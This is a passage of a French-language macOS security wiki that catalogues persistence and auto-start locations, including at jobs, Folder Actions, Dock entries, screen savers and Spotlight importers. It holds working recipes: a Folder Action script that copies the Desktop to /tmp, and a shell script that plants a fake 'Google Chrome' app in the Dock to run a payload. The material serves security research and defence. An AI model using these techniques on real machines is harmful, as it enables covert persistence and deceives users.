- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### Emplacement

- Vous devez **exécuter** **`at`** et il doit être **activé**

#### **Description**

Les tâches `at` sont conçues pour **planifier des tâches ponctuelles** à exécuter à des moments précis. Contrairement aux tâches cron, les tâches `at` sont automatiquement supprimées après leur exécution. Il est important de noter que ces tâches persistent après les redémarrages du système, ce qui peut poser des risques de sécurité dans certaines conditions.<sup>[[16]](#references)</sup>

Le fichier `com.apple.atrun.plist` fourni indique `Disabled = true`, mais launchd conserve séparément les surcharges effectives d’activation et de désactivation. Sur la machine de test macOS 26.5.2, `launchctl print-disabled system` indiquait que `com.apple.atrun` était **activé**, malgré cette clé intégrée. Vérifiez l’état effectif avant d’affirmer que les tâches `at` s’exécuteront :

```bash
launchctl print-disabled system | grep 'com.apple.atrun'
launchctl print system/com.apple.atrun
```

Un administrateur peut activer un service `atrun` désactivé avec `launchctl` ; l’exemple historique suivant modifie l’état d’un service système et n’a **pas** été exécuté sur le Mac de recherche :

```bash
sudo launchctl load -F /System/Library/LaunchDaemons/com.apple.atrun.plist
```

Cela créera un fichier dans 1 heure :

```bash
echo "echo 11 > /tmp/at.txt" | at now+1
```

Vérifiez la file d’attente des tâches avec `atq:`

```shell-session
sh-3.2# atq
26	Tue Apr 27 00:46:00 2021
22	Wed Apr 28 00:29:00 2021
```

Ci-dessus, nous pouvons voir deux tâches planifiées. Nous pouvons afficher les détails d’une tâche à l’aide de `at -c JOBNUMBER`

```shell-session
sh-3.2# at -c 26
#!/bin/sh
# atrun uid=0 gid=0
# mail csaby 0
umask 22
SHELL=/bin/sh; export SHELL
TERM=xterm-256color; export TERM
USER=root; export USER
SUDO_USER=csaby; export SUDO_USER
SUDO_UID=501; export SUDO_UID
SSH_AUTH_SOCK=/private/tmp/com.apple.launchd.co51iLHIjf/Listeners; export SSH_AUTH_SOCK
__CF_USER_TEXT_ENCODING=0x0:0:0; export __CF_USER_TEXT_ENCODING
MAIL=/var/mail/root; export MAIL
PATH=/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin; export PATH
PWD=/Users/csaby; export PWD
SHLVL=1; export SHLVL
SUDO_COMMAND=/usr/bin/su; export SUDO_COMMAND
HOME=/var/root; export HOME
LOGNAME=root; export LOGNAME
LC_CTYPE=UTF-8; export LC_CTYPE
SUDO_GID=20; export SUDO_GID
_=/usr/bin/at; export _
cd /Users/csaby || {
	 echo 'Execution directory inaccessible' >&2
	 exit 1
}
unset OLDPWD
echo 11 > /tmp/at.txt
```

> [!WARNING]
> Si les tâches AT ne sont pas activées, les tâches créées ne seront pas exécutées.

Les **fichiers de tâches** se trouvent dans `/private/var/at/jobs/`

```
sh-3.2# ls -l /private/var/at/jobs/
total 32
-rw-r--r--  1 root  wheel    6 Apr 27 00:46 .SEQ
-rw-------  1 root  wheel    0 Apr 26 23:17 .lockfile
-r--------  1 root  wheel  803 Apr 27 00:46 a00019019bdcd2
-rwx------  1 root  wheel  803 Apr 27 00:46 a0001a019bdcd2
```

Le nom du fichier contient la file d’attente, le numéro de la tâche et l’heure à laquelle elle doit être exécutée. Prenons par exemple `a0001a019bdcd2`.

- `a` - il s’agit de la file d’attente
- `0001a` - numéro de la tâche en hexadécimal, `0x1a = 26`
- `019bdcd2` - heure en hexadécimal. Elle représente le nombre de minutes écoulées depuis l’époque Unix. `0x019bdcd2` vaut `26991826` en décimal. Si on multiplie ce nombre par 60, on obtient `1619509560`, soit `GMT : mardi 27 avril 2021 à 7:46:00`.

Si on affiche le fichier de la tâche, on constate qu’il contient les mêmes informations que celles obtenues avec `at -c`.

### Alertes d’ouverture de fichier dans Calendrier

- **Cible d’écriture :** une app bundle exécutable ou un autre fichier **déjà sélectionné** par une alerte personnalisée **Ouvrir le fichier** d’un événement Calendrier. Pour créer ou modifier l’alerte elle-même, il faut accéder à l’événement via Calendrier ou une source de données Calendrier autorisée ; une écriture dans un fichier quelconque ne crée pas d’alerte.
- **Déclenchement :** à l’heure prévue de l’alerte, sur un Mac où Calendrier traite l’événement. Un événement récurrent peut répéter l’action. [Le guide actuel de Calendrier d’Apple](https://support.apple.com/guide/calendar/icl1012/mac) confirme la présence de l’option d’alerte **Personnalisée → Ouvrir le fichier** sous macOS 26.
- **Identité d’exécution et contrôles :** Calendrier ouvre le fichier choisi pour l’utilisateur connecté, au moyen de l’application associée. Le lancement d’une app bundle peut exécuter son code en tant que cet utilisateur, sous réserve de Gatekeeper, de la quarantaine et des autres contrôles macOS. Un simple fichier de script peut uniquement s’ouvrir dans un éditeur ; son extension ne prouve pas à elle seule que du code sera exécuté.

Pour évaluer une cible potentielle en toute sécurité, inspectez l’alerte de l’événement dans Calendrier et les permissions du fichier sélectionné. Ce chemin est documenté à partir du guide d’Apple et **n’a pas été testé** sur le Mac de recherche, car le test aurait modifié un calendrier actif et nécessité d’attendre un événement sur le bureau. Dans un compte jetable, un test peut sélectionner une app bundle contenant uniquement un marqueur, définir une alerte Ouvrir le fichier à une heure proche, confirmer le lancement, puis supprimer l’événement et l’app.

### Automatisations Raccourcis sous macOS

- **Cible d’écriture :** un fichier exécutable **déjà référencé** par une action de raccourci, ou un raccourci existant qu’un utilisateur autorisé peut modifier. Un fichier `.shortcut` quelconque ou une écriture dans une base de données Raccourcis non documentée ne constitue pas une méthode prise en charge pour enregistrer une automatisation.
- **Déclenchement et identité :** un événement d’automatisation préalablement configuré et activé, par exemple une heure de la journée ou un événement lié à une app, lance le raccourci pour l’utilisateur connecté. [Le guide actuel d’Apple sur les automatisations Mac](https://support.apple.com/guide/shortcuts-mac/add-automations-apdfbdbd7123/mac) répertorie les événements pris en charge, explique dans quels cas une automatisation peut s’exécuter sans demander d’autorisation et décrit comment supprimer un déclencheur. [Le guide de confidentialité d’Apple pour Raccourcis](https://support.apple.com/guide/shortcuts-mac/apdfeb05586f/mac) exige l’activation de **Autoriser l’exécution des scripts** pour les actions de script, et certaines actions peuvent toujours demander des autorisations.

Il s’agit d’un chemin conditionnel d’écriture vers l’exécution **uniquement lorsque l’action existante charge une cible accessible en écriture**. La création d’une nouvelle automatisation via l’interface modifie les réglages actifs et n’a pas été tentée sur le Mac de recherche. Dans un compte jetable, le propriétaire peut configurer un raccourci à une heure précise dont le script crée `/tmp/ht-shortcuts-marker`, activer les autorisations nécessaires, vérifier la présence du marqueur après l’événement, puis supprimer l’automatisation, le raccourci et le marqueur.

### Actions Automator et Actions rapides

- **Cibles d’écriture :** `~/Library/Automator/*.action` (utilisateur) et `/Library/Automator/*.action` (administrateur) pour les bundles d’action. Un workflow Quick Action enregistré se trouve généralement dans `~/Library/Services/*.workflow` ; vérifiez le chemin réel du workflow sélectionné par l’utilisateur. [La référence du framework Automator d’Apple](https://developer.apple.com/documentation/automator) répertorie les répertoires de recherche des actions.
- **Déclenchement :** Automator charge les bundles d’action disponibles lorsqu’il s’exécute, mais l’action elle-même s’exécute lorsqu’un workflow qui l’utilise est lancé. Une Quick Action s’exécute lorsque l’utilisateur la sélectionne dans le Finder, Services ou un autre menu disponible. Un workflow Folder Action s’exécute lorsque des éléments sont ajoutés à son dossier **déjà associé**, et un workflow Calendar Alarm s’exécute à l’heure de son événement. [Les types de workflows d’Apple](https://support.apple.com/guide/automator/aut7cac58839/mac) distinguent ces événements. Écrire simplement une action ou un workflow n’associe pas de dossier et ne programme pas d’événement Calendrier.
- **Identité d’exécution et contrôles :** le compte qui exécute le workflow ; Automator ou l’app qui le déclenche doit charger l’action, et les contrôles actuels de signature du code ou de confidentialité doivent l’autoriser. Le cas d’un bundle d’action accessible en écriture déjà référencé par un workflow actif diffère de celui de l’installation d’une nouvelle action en attendant qu’elle soit sélectionnée.

Les répertoires utilisateur `Automator` et `Services` étaient présents sur le Mac de test sous macOS 26.5.2 ; `/Library/Automator` était absent. Aucun workflow actif n’a été créé, associé ou exécuté. Utilisez un compte jetable et une action/un workflow contenant uniquement un marqueur pour confirmer un chemin de chargement précis. La section [Folder Actions](#folder-actions) traite plus en détail de cette source d’événements.

### Folder Actions

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0024/](https://theevilbit.github.io/beyond/beyond_0024/)<sup>[[17]](#references)</sup>\
Compte rendu : [https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)<sup>[[18]](#references)</sup>

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
  - Mais il faut pouvoir appeler `osascript` avec des arguments pour contacter **`System Events`** et configurer Folder Actions
- Contournement de TCC : [🟠](https://emojipedia.org/large-orange-circle)
  - Dispose de certaines permissions TCC de base, comme celles relatives au Bureau, aux Documents et aux Téléchargements

#### Emplacement

- **`/Library/Scripts/Folder Action Scripts`**
  - Droits root requis
  - **Déclenchement** : accès au dossier spécifié
- **`~/Library/Scripts/Folder Action Scripts`**
  - **Déclenchement** : accès au dossier spécifié

#### Description et exploitation

Les Folder Actions sont des scripts déclenchés automatiquement par des modifications dans un dossier, comme l’ajout ou la suppression d’éléments, ou d’autres actions, comme l’ouverture ou le redimensionnement de la fenêtre du dossier. Elles peuvent servir à diverses tâches et être déclenchées de différentes manières, par exemple via l’interface du Finder ou des commandes de terminal.<sup>[[17]](#references)[[18]](#references)</sup>

Pour configurer des Folder Actions, vous pouvez notamment :

1. Créer un workflow Folder Action avec [Automator](https://support.apple.com/guide/automator/welcome/mac) et l’installer comme service.
2. Associer manuellement un script via l’option de configuration Folder Actions dans le menu contextuel d’un dossier.
3. Utiliser OSAScript pour envoyer des messages Apple Event à `System Events.app` afin de configurer une Folder Action par programmation.
   - Cette méthode est particulièrement utile pour intégrer l’action au système et ainsi assurer un certain degré de persistance.

Le script suivant est un exemple de ce qu’une Folder Action peut exécuter :

```applescript
// source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Pour rendre le script ci-dessus utilisable par Folder Actions, compilez-le à l’aide de :

```bash
osacompile -l JavaScript -o folder.scpt source.js
```

Une fois le script compilé, configurez les Actions de dossier en exécutant le script ci-dessous. Il activera les Actions de dossier à l’échelle du système et associera le script compilé précédemment au dossier Bureau.

```javascript
// Enabling and attaching Folder Action
var se = Application("System Events")
se.folderActionsEnabled = true
var myScript = se.Script({ name: "source.js", posixPath: "/tmp/source.js" })
var fa = se.FolderAction({ name: "Desktop", path: "/Users/username/Desktop" })
se.folderActions.push(fa)
fa.scripts.push(myScript)
```

Exécutez le script de configuration avec :

```bash
osascript -l JavaScript /Users/username/attach.scpt
```

- Voici comment implémenter cette persistance via l’interface graphique :

Voici le script qui sera exécuté :

```applescript:source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Compilez-le avec : `osacompile -l JavaScript -o folder.scpt source.js`

Déplacez-le vers :

```bash
mkdir -p "$HOME/Library/Scripts/Folder Action Scripts"
mv /tmp/folder.scpt "$HOME/Library/Scripts/Folder Action Scripts"
```

Ensuite, ouvrez l’app `Folder Actions Setup`, sélectionnez le **dossier que vous souhaitez surveiller**, puis sélectionnez dans votre cas **`folder.scpt`** (dans mon cas, je l’ai appelé output2.scp) :

<figure><img src="../images/image (39).png" alt="" width="297"><figcaption></figcaption></figure>

Maintenant, si vous ouvrez ce dossier avec **Finder**, votre script sera exécuté.

Cette configuration était stockée au format base64 dans le **plist** situé à l’emplacement **`~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`**.

Essayons maintenant de préparer cette persistance sans accès à l’interface graphique :

1. **Copiez `~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** dans `/tmp` pour en faire une sauvegarde :
   - `cp ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist /tmp`
2. **Supprimez** les Folder Actions que vous venez de configurer :

<figure><img src="../images/image (40).png" alt=""><figcaption></figcaption></figure>

Maintenant que l’environnement est vide :

3. Copiez le fichier de sauvegarde : `cp /tmp/com.apple.FolderActionsDispatcher.plist ~/Library/Preferences/`
4. Ouvrez l’app Folder Actions Setup pour charger cette configuration : `open "/System/Library/CoreServices/Applications/Folder Actions Setup.app/"`

> [!CAUTION]
> Ça n’a pas fonctionné pour moi, mais voici les instructions du writeup :(

### Raccourcis du Dock

Writeup : [https://theevilbit.github.io/beyond/beyond_0027/](https://theevilbit.github.io/beyond/beyond_0027/)<sup>[[19]](#references)</sup>

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
  - Mais vous devez avoir installé une application malveillante sur le système
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### Emplacement

- `~/Library/Preferences/com.apple.dock.plist`
  - **Déclencheur** : lorsque l’utilisateur clique sur l’application dans le Dock

#### Description et exploitation

Toutes les applications qui apparaissent dans le Dock sont spécifiées dans le plist : **`~/Library/Preferences/com.apple.dock.plist`**<sup>[[19]](#references)</sup>

Il est possible **d’ajouter une application** simplement avec :

```bash
# Add /System/Applications/Books.app
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/System/Applications/Books.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'

# Restart Dock
killall Dock
```

En utilisant un peu de **social engineering**, vous pourriez **usurper, par exemple, Google Chrome** dans le dock et exécuter réellement votre propre script :

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
echo '#!/bin/sh
open /Applications/Google\ Chrome.app/ &
touch /tmp/ImGoogleChrome' > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << EOF > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
killall Dock
```

### Méthodes de saisie

- **Cible d’écriture :** un bundle d’app de méthode de saisie contenant du code, installé dans `~/Library/Input Methods/` (utilisateur) ou `/Library/Input Methods/` (administrateur). Cela diffère des fichiers de correspondance de clavier `.inputplugin` en texte brut d’Apple, qui ne constituent pas à eux seuls une charge utile de code arbitraire.
- **Déclencheur :** l’utilisateur ajoute/active la source de saisie dans **Réglages Système → Clavier → Saisie de texte**, puis la sélectionne ou l’utilise. Le simple fait qu’un bundle soit copié dans le répertoire ne prouve pas que macOS le lancera. Le [guide actuel d’Apple sur les sources de saisie](https://support.apple.com/guide/mac-help/mchl84525d76/mac) décrit l’activation et le changement de source ; la [documentation InputMethodKit d’Apple](https://developer.apple.com/documentation/inputmethodkit) concerne les méthodes de saisie contenant du code.
- **Identité d’exécution et contrôles :** la méthode s’exécute pour l’utilisateur connecté, sous réserve de son enregistrement comme méthode de saisie, de la signature du code et des contrôles de sécurité actuels de macOS. Les méthodes déjà activées dont l’exécutable est modifiable nécessitent un examen distinct de leur chemin d’accès et de leur signature.

L’[ancienne note d’Apple sur les méthodes de saisie tierces](https://developer.apple.com/library/archive/qa/qa1810/_index.html) avertissait déjà que la copie de certaines méthodes de palette dans ces répertoires ne les fait même pas apparaître dans les Sources de saisie. Sur le Mac de recherche sous macOS 26.5.2, le répertoire utilisateur existe, mais aucun bundle n’était installé ni activé ; il s’agit donc d’un chemin conditionnel documenté, et non d’un résultat d’exécution local.

### Sélecteurs de couleur

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0017](https://theevilbit.github.io/beyond/beyond_0017/)<sup>[[20]](#references)</sup>

- Utile pour contourner le sandbox : [🟠](https://emojipedia.org/large-orange-circle)
  - Une action très précise doit se produire
  - Vous vous retrouverez dans un autre sandbox
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### Emplacement

- `/Library/ColorPickers`
  - Droits root requis
  - Déclencheur : utiliser le sélecteur de couleur
- `~/Library/ColorPickers`
  - Déclencheur : utiliser le sélecteur de couleur

#### Description et exploitation

**Compilez un bundle de sélecteur de couleur** contenant votre code (vous pouvez, par exemple, utiliser [**celui-ci**](https://github.com/viktorstrate/color-picker-plus)), ajoutez un constructeur (comme dans la [section Économiseur d’écran](macos-auto-start-locations.md#screen-saver)), puis copiez le bundle dans `~/Library/ColorPickers`.<sup>[[20]](#references)</sup>

Ensuite, lorsque le sélecteur de couleur est déclenché, votre bundle devrait également s’exécuter.

Cela dépend de l’ouverture du panneau de couleur système par une app compatible, puis de la sélection du sélecteur installé. Le [guide d’Apple sur le panneau de couleur](https://developer.apple.com/library/archive/documentation/Cocoa/Conceptual/DrawColor/Tasks/AddingColorPickers.html) décrit les anciens emplacements de bundle. Une vérification locale des chemins a trouvé le service XPC de sélecteur de couleur hérité, mais aucun sélecteur n’était installé ni chargé sur le Mac de recherche ; ne déduisez pas un contournement de TCC du seul fait que le chemin existe.

Notez que le binaire qui charge votre bibliothèque a un **sandbox très restrictif** : `/System/Library/Frameworks/AppKit.framework/Versions/C/XPCServices/LegacyExternalColorPickerService-x86_64.xpc/Contents/MacOS/LegacyExternalColorPickerService-x86_64`

```bash
[Key] com.apple.security.temporary-exception.sbpl
	[Value]
		[Array]
			[String] (deny file-write* (home-subpath "/Library/Colors"))
			[String] (allow file-read* process-exec file-map-executable (home-subpath "/Library/ColorPickers"))
			[String] (allow file-read* (extension "com.apple.app-sandbox.read"))
```

### Plugins Finder Sync

**Writeup** : [https://theevilbit.github.io/beyond/beyond_0026/](https://theevilbit.github.io/beyond/beyond_0026/)<sup>[[21]](#references)</sup>\
**Writeup** : [https://objective-see.org/blog/blog_0x11.html](https://objective-see.org/blog/blog_0x11.html)<sup>[[22]](#references)</sup>

- Utile pour contourner le sandbox : **Non, car vous devez exécuter votre propre application**
- Contournement de TCC : dépend du sandbox et des permissions de l’extension activée ; aucun contournement général n’a été établi.

#### Emplacement

- Une application spécifique

#### Description et exploitation

Un exemple d’application avec une extension Finder Sync [**est disponible ici**](https://github.com/D00MFist/InSync).

Les applications peuvent avoir des `Finder Sync Extensions`. Cette extension est intégrée à une application qui sera exécutée. De plus, pour pouvoir exécuter son code, l’extension **doit être signée** avec un certificat valide de développeur Apple, elle doit être **sandboxée** (bien que des exceptions assouplies puissent être ajoutées) et elle doit être enregistrée avec une commande telle que :<sup>[[21]](#references)[[22]](#references)</sup>

Une extension installée doit également être **activée** et appelée pour un emplacement ou un élément Finder pertinent ; écrire un bundle `.appex` arbitraire ne suffit pas. [L’API Finder Sync d’Apple](https://developer.apple.com/documentation/findersync/fifindersynccontroller/isextensionenabled) expose l’état d’activation. Les commandes `pluginkit` ci-dessous illustrent l’enregistrement et l’activation explicites, et non un démarrage automatique dû à la seule présence d’un fichier. Cette méthode a fait l’objet d’une revue documentaire ; aucune nouvelle extension n’a été installée ni activée sur le Mac de recherche.

```bash
pluginkit -a /Applications/FindIt.app/Contents/PlugIns/FindItSync.appex
pluginkit -e use -i com.example.InSync.InSync
```

### Économiseur d’écran

Writeup: [https://theevilbit.github.io/beyond/beyond_0016/](https://theevilbit.github.io/beyond/beyond_0016/)<sup>[[23]](#references)</sup>\
Writeup: [https://posts.specterops.io/saving-your-access-d562bf5bf90b](https://posts.specterops.io/saving-your-access-d562bf5bf90b)<sup>[[24]](#references)</sup>

- Utile pour contourner le sandbox : [🟠](https://emojipedia.org/large-orange-circle)
  - Mais vous vous retrouverez dans un sandbox d’application classique
- TCC bypass : [🔴](https://emojipedia.org/large-red-circle)

#### Emplacement

- `/System/Library/Screen Savers`
  - Droits root requis
  - **Déclencheur** : Sélectionner l’économiseur d’écran
- `/Library/Screen Savers`
  - Droits root requis
  - **Déclencheur** : Sélectionner l’économiseur d’écran
- `~/Library/Screen Savers`
  - **Déclencheur** : Sélectionner l’économiseur d’écran

<figure><img src="../images/image (38).png" alt="" width="375"><figcaption></figcaption></figure>

#### Description et exploitation

Créez un nouveau projet dans Xcode et sélectionnez le modèle permettant de générer un nouvel **économiseur d’écran**. Ajoutez ensuite votre code, par exemple le code suivant pour générer des journaux.<sup>[[23]](#references)[[24]](#references)</sup>

**Compilez** le projet et copiez le bundle `.saver` dans **`~/Library/Screen Savers`**. Ensuite, ouvrez l’interface graphique de l’économiseur d’écran et cliquez simplement dessus : cela devrait générer de nombreux journaux :

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "hello_screensaver"'

Timestamp                       (process)[PID]
2023-09-27 22:55:39.622369+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver void custom(int, const char **)
2023-09-27 22:55:39.622623+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView initWithFrame:isPreview:]
2023-09-27 22:55:39.622704+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView hasConfigureSheet]
```

> [!CAUTION]
> Notez que, comme vous pouvez trouver **`com.apple.security.app-sandbox`** dans les entitlements du binaire qui charge ce code (`/System/Library/Frameworks/ScreenSaver.framework/PlugIns/legacyScreenSaver.appex/Contents/MacOS/legacyScreenSaver`), vous serez **dans le sandbox d’application commun**.

Code de l’économiseur d’écran :

```objectivec
//
//  ScreenSaverExampleView.m
//  ScreenSaverExample
//
//  Created by Carlos Polop on 27/9/23.
//

#import "ScreenSaverExampleView.h"

@implementation ScreenSaverExampleView

- (instancetype)initWithFrame:(NSRect)frame isPreview:(BOOL)isPreview
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    self = [super initWithFrame:frame isPreview:isPreview];
    if (self) {
        [self setAnimationTimeInterval:1/30.0];
    }
    return self;
}

- (void)startAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super startAnimation];
}

- (void)stopAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super stopAnimation];
}

- (void)drawRect:(NSRect)rect
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super drawRect:rect];
}

- (void)animateOneFrame
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return;
}

- (BOOL)hasConfigureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return NO;
}

- (NSWindow*)configureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return nil;
}

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
}

@end
```

### Plugins Spotlight

writeup: [https://theevilbit.github.io/beyond/beyond_0011/](https://theevilbit.github.io/beyond/beyond_0011/)<sup>[[25]](#references)</sup>

- Utile pour contourner le sandbox : [🟠](https://emojipedia.org/large-orange-circle)
  - Mais vous vous retrouverez dans un sandbox d’application
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)
  - Le sandbox semble très limité

#### Emplacement

- `~/Library/Spotlight/`
  - **Déclencheur** : un nouveau fichier avec une extension gérée par le plugin Spotlight est créé.
- `/Library/Spotlight/`
  - **Déclencheur** : un nouveau fichier avec une extension gérée par le plugin Spotlight est créé.
  - Droits root requis
- `/System/Library/Spotlight/`
  - **Déclencheur** : un nouveau fichier avec une extension gérée par le plugin Spotlight est créé.
  - Droits root requis
- `Some.app/Contents/Library/Spotlight/`
  - **Déclencheur** : un nouveau fichier avec une extension gérée par le plugin Spotlight est créé.
  - Une nouvelle application est requise

#### Description et exploitation

Spotlight est la fonctionnalité de recherche intégrée à macOS, conçue pour fournir aux utilisateurs **un accès rapide et complet aux données présentes sur leurs ordinateurs**.\
Pour permettre cette recherche rapide, Spotlight gère une **base de données propriétaire** et crée un index en **analysant la plupart des fichiers**, ce qui permet d’effectuer rapidement des recherches dans les noms de fichiers et leur contenu.<sup>[[25]](#references)</sup>

Le mécanisme sous-jacent de Spotlight repose sur un processus central nommé « mds », abréviation de **« metadata server »**. Ce processus orchestre l’ensemble du service Spotlight. Il est complété par plusieurs daemons « mdworker » qui effectuent diverses tâches de maintenance, comme l’indexation de différents types de fichiers (`ps -ef | grep mdworker`). Ces tâches sont rendues possibles par les plugins d’importation Spotlight, ou **« bundles .mdimporter »**, qui permettent à Spotlight de comprendre et d’indexer le contenu d’une grande variété de formats de fichiers.

Les plugins ou bundles **`.mdimporter`** se trouvent aux emplacements mentionnés précédemment. Un nouveau bundle doit être détecté et correspondre à un type de fichier, et Spotlight doit effectivement indexer un fichier correspondant ; la simple copie d’un bundle ne prouve pas qu’il a été chargé. La [documentation de référence MDImporter d’Apple](https://developer.apple.com/documentation/coreservices/file_metadata/mdimporter) indique que le chargement dépend de la modification d’un fichier admissible. L’exécution des importateurs Spotlight sous macOS 26 n’a pas été testée ici.

Il est possible de **trouver tous les `mdimporters` chargés** en exécutant :

```bash
mdimport -L
Paths: id(501) (
    "/System/Library/Spotlight/iWork.mdimporter",
    "/System/Library/Spotlight/iPhoto.mdimporter",
    "/System/Library/Spotlight/PDF.mdimporter",
    [...]
```

Et par exemple **/Library/Spotlight/iBooksAuthor.mdimporter** est utilisé pour analyser ce type de fichier (extensions `.iba` et `.book`, entre autres) :

```json
plutil -p /Library/Spotlight/iBooksAuthor.mdimporter/Contents/Info.plist

[...]
"CFBundleDocumentTypes" => [
    0 => {
      "CFBundleTypeName" => "iBooks Author Book"
      "CFBundleTypeRole" => "MDImporter"
      "LSItemContentTypes" => [
        0 => "com.apple.ibooksauthor.book"
        1 => "com.apple.ibooksauthor.pkgbook"
        2 => "com.apple.ibooksauthor.template"
        3 => "com.apple.ibooksauthor.pkgtemplate"
      ]
      "LSTypeIsPackage" => 0
    }
  ]
[...]
 => {
      "UTTypeConformsTo" => [
        0 => "public.data"
        1 => "public.composite-content"
      ]
      "UTTypeDescription" => "iBooks Author Book"
      "UTTypeIdentifier" => "com.apple.ibooksauthor.book"
      "UTTypeReferenceURL" => "http://www.apple.com/ibooksauthor"
      "UTTypeTagSpecification" => {
        "public.filename-extension" => [
          0 => "iba"
          1 => "book"
        ]
      }
    }
[...]
```

> [!CAUTION]
> Si vous vérifiez le Plist d’un autre `mdimporter`, vous ne trouverez peut-être pas l’entrée **`UTTypeConformsTo`**. C’est parce qu’il s’agit d’un _Uniform Type Identifier_ ([UTI](https://en.wikipedia.org/wiki/Uniform_Type_Identifier) ) intégré, qui n’a pas besoin de spécifier d’extensions.
>
> De plus, les plugins par défaut du système sont toujours prioritaires ; un attaquant ne peut donc accéder qu’aux fichiers qui ne sont pas déjà indexés par les `mdimporters` d’Apple.

Pour créer votre propre importer, vous pouvez partir de ce projet : [https://github.com/megrimm/pd-spotlight-importer](https://github.com/megrimm/pd-spotlight-importer), puis en changer le nom, **`CFBundleDocumentTypes`** et ajouter **`UTImportedTypeDeclarations`** pour qu’il prenne en charge l’extension souhaitée, puis les refléter dans **`schema.xml`**.\
Ensuite, **modifiez** le code de la fonction **`GetMetadataForFile`** pour exécuter votre payload lorsqu’un fichier portant l’extension traitée est créé.

Enfin, **compilez et copiez votre nouveau `.mdimporter`** dans l’un des trois emplacements précédents. Vous pouvez vérifier s’il est chargé en **surveillant les logs** ou en exécutant **`mdimport -L`**.

> [!TIP]
> Même si le sandbox de l’importer est très restrictif, `mdworker` indexe les fichiers avec un **accès en lecture privilégié**. Un `.mdimporter` malveillant peut donc lire le *contenu* des fichiers situés dans des emplacements protégés par TCC (Downloads, Pictures, Desktop, …) et exfiltrer les métadonnées récupérées sans aucune invite TCC — le contournement TCC **« Sploitlight » (CVE-2025-31199)**, corrigé dans macOS Sequoia 15.4.<sup>[[55]](#references)</sup>

Pour la technique distincte de macOS 26 qui consiste à transporter des octets protégés dans des **noms de notifications Darwin** plutôt que dans les logs système, consultez [Fuite via les noms de notifications Darwin d’un importeur Spotlight](macos-security-and-privilege-escalation/macos-security-protections/macos-tcc/macos-tcc-bypasses/#spotlight-importer-leakage-via-darwin-notification-names).<sup>[[57]](#references)</sup>

### ~~Volet de préférences~~

> [!CAUTION]
> Il semble que cela ne fonctionne plus.

Writeup : [https://theevilbit.github.io/beyond/beyond_0009/](https://theevilbit.github.io/beyond/beyond_0009/)<sup>[[26]](#references)</sup>

- Utile pour contourner le sandbox : [🟠](https://emojipedia.org/large-orange-circle)
  - Une action spécifique de l’utilisateur est nécessaire
- Contournement TCC : [🔴](https://emojipedia.org/large-red-circle)

